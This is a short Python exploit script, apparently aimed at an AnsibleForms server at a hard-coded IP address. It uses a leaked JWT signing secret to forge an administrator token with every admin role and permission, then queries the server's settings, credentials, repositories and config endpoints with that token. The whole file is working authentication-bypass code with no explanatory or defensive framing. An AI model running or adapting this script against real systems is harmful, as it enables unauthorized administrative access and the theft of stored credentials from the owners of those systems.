import base64, hmac, hashlib, json, time, urllib.request, urllib.error, sys
B = "http://52.64.166.37:20165"
SECRET = b"j6fz%Q9S2YJC?x|u"
def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b"=").decode()
def forge(user, extra=None):
    hdr = {"alg": "HS256", "typ": "JWT"}
    payload = {"user": user, "access": True, "iss": "ansibleforms", "iat": int(time.time()), "exp": int(time.time()) + 3600}
    if extra: payload.update(extra)
    h = b64u(json.dumps(hdr, separators=(",", ":")).encode())
    p = b64u(json.dumps(payload, separators=(",", ":")).encode())
    sig = b64u(hmac.new(SECRET, f"{h}.{p}".encode(), hashlib.sha256).digest())
    return f"{h}.{p}.{sig}"
def req(method, path, token, data=None):
    r = urllib.request.Request(B + path, data=json.dumps(data).encode() if data is not None else None,
        headers={"Content-Type": "application/json", "Authorization": f"Bearer {token}"}, method=method)
    try:
        with urllib.request.urlopen(r, timeout=15) as resp: return resp.status, resp.read().decode()[:800]
    except urllib.error.HTTPError as e: return e.code, e.read().decode()[:400]
    except Exception as e: return -1, str(e)[:200]

admin = {
  "id": 1, "username": "administrator", "type": "local", "email": "admin@local",
  "groups": [], "roles": ["public", "admin"],
  "options": {
    "showSettings": True, "showDesigner": True, "showLogs": True, "allowBackupOps": True,
    "allowScheduledJobs": True, "allowStoredJobs": True, "allowLogin": True, "enableLogin": True,
    "showJobs": True, "showRepositories": True, "allowRepositories": True, "showCredentials": True,
    "allowCredentials": True, "showAllJobs": True, "allowJobDelete": True, "allowJobApprove": True,
    "showUsers": True, "showGroups": True, "allowUsers": True, "allowGroups": True
  }
}
tok = forge(admin)
print("token len", len(tok))
for path in ["/api/v2/profile", "/api/v2/settings", "/api/v2/group", "/api/v2/credential", "/api/v2/repository", "/api/v2/config"]:
    st, body = req("GET", path, tok)
    print("="*10, path, st)
    print(body[:500])
